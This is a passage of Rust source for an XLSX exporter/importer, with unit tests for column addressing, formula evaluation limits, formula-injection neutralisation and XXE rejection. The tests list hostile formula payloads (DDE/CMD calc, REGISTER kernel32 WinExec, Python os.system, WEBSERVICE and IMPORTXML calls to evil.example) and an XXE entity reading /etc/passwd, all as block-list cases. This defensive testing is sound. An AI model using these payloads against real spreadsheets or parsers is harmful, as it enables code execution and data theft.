<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets>
{entries}  </sheets>
</workbook>
"#
    )
}

fn build_workbook_rels(sheet_count: usize) -> String {
    let mut xml = String::from(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rIdStyles" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>
  <Relationship Id="rIdSharedStrings" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/sharedStrings" Target="sharedStrings.xml"/>
"#,
    );
    for n in 1..=sheet_count {
        xml.push_str(&format!(
            r#"  <Relationship Id="rIdSheet{n}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet{n}.xml"/>"#
        ));
        xml.push('\n');
    }
    xml.push_str("</Relationships>\n");
    xml
}

fn build_shared_strings_xml(strings: &[String]) -> String {
    let mut xml = format!(
        r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="{}" uniqueCount="{}">
"#,
        strings.len(),
        strings.len()
    );
    for s in strings {
        xml.push_str(&format!(
            r#"  <si><t xml:space="preserve">{}</t></si>"#,
            xml_escape(s)
        ));
        xml.push('\n');
    }
    xml.push_str("</sst>\n");
    xml
}

const ROOT_RELS: &str = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>
</Relationships>
"#;

const STYLES_XML: &str = r#"<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<styleSheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <fonts count="2">
    <font><sz val="11"/><name val="Calibri"/></font>
    <font><b/><sz val="11"/><name val="Calibri"/></font>
  </fonts>
  <fills count="1"><fill><patternFill patternType="none"/></fill></fills>
  <borders count="1"><border/></borders>
  <cellStyleXfs count="1"><xf numFmtId="0" fontId="0" fillId="0" borderId="0"/></cellStyleXfs>
  <cellXfs count="2">
    <xf numFmtId="0" fontId="0" fillId="0" borderId="0" xfId="0"/>
    <xf numFmtId="0" fontId="1" fillId="0" borderId="0" xfId="0" applyFont="1"/>
  </cellXfs>
</styleSheet>
"#;

#[cfg(test)]
mod tests {
    use super::*;
    use heyho_core::xml::validate_well_formed_xml;

    #[test]
    fn xlsx_preserves_live_formulas_cached_values_and_freeze_panes() {
        let csv = "Item,Score\nA,10\nB,20\nTotal,=SUM(B2:B3)\n";
        let book = spreadsheet_from_markdown_or_csv(csv);
        let bytes = export_xlsx_bytes(&book).unwrap();
        let zr = ZipReader::from_bytes(&bytes).unwrap();
        let sheet1 = zr.read_text("xl/worksheets/sheet1.xml").unwrap();
        validate_well_formed_xml(&sheet1).unwrap();
        assert!(sheet1.contains(r#"state="frozen""#));
        assert!(sheet1.contains("<f>SUM(B2:B3)</f><v>30</v>"));
    }

    #[test]
    fn xlsx_hardened_against_panics_formula_injection_and_supports_col_aa_to_xfd_and_import() {
        // Column letters beyond Z up to Excel XFD
        assert_eq!(col_index_to_letters(0), "A");
        assert_eq!(col_index_to_letters(25), "Z");
        assert_eq!(col_index_to_letters(26), "AA");
        assert_eq!(col_index_to_letters(27), "AB");
        assert_eq!(col_index_to_letters(701), "ZZ");
        assert_eq!(col_index_to_letters(702), "AAA");
        assert_eq!(col_index_to_letters(16_383), "XFD");
        assert_eq!(parse_a1("AA1"), Some((26, 0)));
        assert_eq!(parse_a1("XFD1048576"), Some((16_383, 1_048_575)));
        assert_eq!(parse_a1("XFE1"), None);
        assert_eq!(parse_a1("AAAAAAAAAAAAAAAAAAAA1"), None);

        // NEW-07: Previously instant slice-inversion panic & billion-iteration hang
        let hostile_rows = vec![
            vec![CellValue::Number(1.0), CellValue::Number(2.0)],
            vec![CellValue::Number(3.0), CellValue::Number(4.0)],
        ];
        assert_eq!(evaluate_basic_formula("A1)+(B1", &hostile_rows), None);
        assert_eq!(
            evaluate_basic_formula("SUM(A1:A999999999)", &hostile_rows),
            None
        );
        assert_eq!(
            evaluate_basic_formula("SUM(A1:A1048576)", &hostile_rows),
            Some(4.0)
        );

        // Formula injection neutralization on raw text cells and dangerous CSV formulas
        let book = Spreadsheet {
            sheets: vec![Sheet {
                name: "Data:1/2?".into(),
                rows: vec![
                    (0..30)
                        .map(|i| CellValue::Text(format!("Col{}", i + 1)))
                        .collect(),
                    vec![
                        CellValue::Text("=CMD|'/C calc'!A0".into()),
                        CellValue::Text("+1+1".into()),
                        CellValue::Text("-2+3".into()),
                        CellValue::Text("@SUM(1,2)".into()),
                        CellValue::Number(f64::NAN),
                    ],
                ],
                freeze_header_row: true,
            }],
        };
        let bytes = export_xlsx_bytes(&book).unwrap();
        let zr = ZipReader::from_bytes(&bytes).unwrap();
        let sst = zr.read_text("xl/sharedStrings.xml").unwrap();
        let sh1 = zr.read_text("xl/worksheets/sheet1.xml").unwrap();
        validate_well_formed_xml(&sst).unwrap();
        validate_well_formed_xml(&sh1).unwrap();
        assert!(sh1.contains(r#"r="AA1""#));
        assert!(sh1.contains(r#"r="AD1""#));
        assert!(!sh1.contains("NaN"));
        assert!(sst.contains("&apos;=CMD"));
        assert!(sst.contains("&apos;+1+1"));
        assert!(sst.contains("&apos;-2+3"));
        assert!(sst.contains("&apos;@SUM(1,2)"));

        // Import back to Markdown
        let md = import_xlsx_to_markdown(&bytes).unwrap();
        assert!(md.contains("## Data12"));
        assert!(md.contains("Col27"));
        assert!(md.contains("Col30"));
    }

    #[test]
    fn rt2_xlsx_blocks_obfuscated_dangerous_formulas_control_prefixes_and_xxe() {
        // 1. Whitespace before `(` and arbitrary dotted namespace prefixes + external URIs
        for bad_formula in [
            "DDE (\"cmd\",\"/c calc\",\"!\")",
            "INFO\t(\"directory\")",
            "SQL.REQUEST(\"DSN=x\")",
            "com.acme.SQL.REQUEST (\"DSN=x\")",
            "_xlfn.RTD(\"prog\",\"\",\"topic\")",
            "REGISTER (\"kernel32\",\"WinExec\")",
            "_xll.REGISTER.ID (\"kernel32\",\"WinExec\")",
            "_xlfn.FILTERXML(\"<a/>\",\"//a\")",
            "EUROCONVERT (1,\"FRF\",\"EUR\")",
            "CALL   (\"user32\",\"MessageBoxA\")",
            "EXEC (\"sh\")",
            "SYSTEM (\"id\")",
            "SHELL (\"id\")",
            "CMD (\"/c calc\")",
            "_xlfn.WEBSERVICE (\"https://evil.example/leak\")",
            "HYPERLINK (\"https://evil.example\",\"click\")",
            "IMPORTXML (\"https://evil.example\",\"//a\")",
            "IMPORTDATA (\"https://evil.example/x.csv\")",
            "IMPORTFEED (\"https://evil.example/rss\")",
            "IMPORTHTML (\"https://evil.example\",\"table\",1)",
            "IMPORTRANGE (\"id\",\"A1:B2\")",
            "CELL (\"filename\", A1)",
            "_xlfn.CUBEVALUE (\"conn\",\"[Measures].[X]\")",
            "_xlfn.CUBEMEMBER (\"conn\",\"[Dim].[X]\")",
            "_xlfn._xlws.PY (\"import os; os.system('id')\")",
            "_xlfn.IMAGE (\"https://evil.example/p.png\")",
            "'http://evil.example/[book.xlsx]Sheet1'!A1",
            "'file:///etc/passwd'#$Sheet1.A1",
        ] {
            assert!(
                is_dangerous_formula(bad_formula),
                "expected is_dangerous_formula to block: {bad_formula}"
            );
            assert!(
                matches!(parse_cell(&format!("={bad_formula}")), CellValue::Text(_)),
                "expected parse_cell to demote dangerous formula to Text: {bad_formula}"
            );
        }

        // Legitimate safe math formulas remain allowed
        for ok_formula in [
            "SUM(A1:A10)",
            "AVERAGE(B2:B20)",
            "MIN(C1:C5)",
            "MAX(D1:D5)",
            "HAPPY(A1)",
        ] {
            assert!(
                !is_dangerous_formula(ok_formula),
                "safe formula falsely blocked: {ok_formula}"
            );
        }

        // 2. neutralize_formula_text strips control/C1/BOM/ZWSP/invisible chars while preserving pure signed numbers
        for must_neutralize in [
            "\x00=1+1",
            "\x0b=CMD|'/C calc'!A0",
            "\x1f+1+1",
            "\x7f@SUM(1,2)",
            "\u{0085}=WEBSERVICE(\"x\")",
            "\u{feff}=INFO(\"directory\")",
            "\u{200b}=HYPERLINK(\"http://x\")",
            "\u{200f}+1+1",
            "\u{202e}-2+3",
            "\u{2060}@SUM(A1:A2)",
            "\u{00ad}=1+1",
            "\u{180e}=1+1",
            "-42\n",
            "-42\r",
            "-42\x00",
            "-inf",
            "+NaN",
            "\u{200b}-42",
        ] {
            let out = neutralize_formula_text(must_neutralize);
            assert!(
                out.starts_with('\''),
                "expected neutralize_formula_text to quote {must_neutralize:?}, got {out:?}"
            );
        }
        assert_eq!(neutralize_formula_text("-42.5"), "-42.5");
        assert_eq!(neutralize_formula_text("+3.14"), "+3.14");
        assert_eq!(neutralize_formula_text("plain text"), "plain text");

        // 3. import_xlsx_bytes rejects XXE/DTD across XML and .rels members BEFORE parsing
        let mut zw = ZipWriter::new();
        zw.add_deflated(
            "xl/workbook.xml",
            br#"<?xml version="1.0"?><!DOCTYPE workbook [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><workbook/>"#,
        )
        .unwrap();
        let evil_xlsx = zw.finish().unwrap();
        assert!(matches!(
            import_xlsx_bytes(&evil_xlsx),
            Err(HeyHoError::SecurityViolation(_))
        ));
    }
}
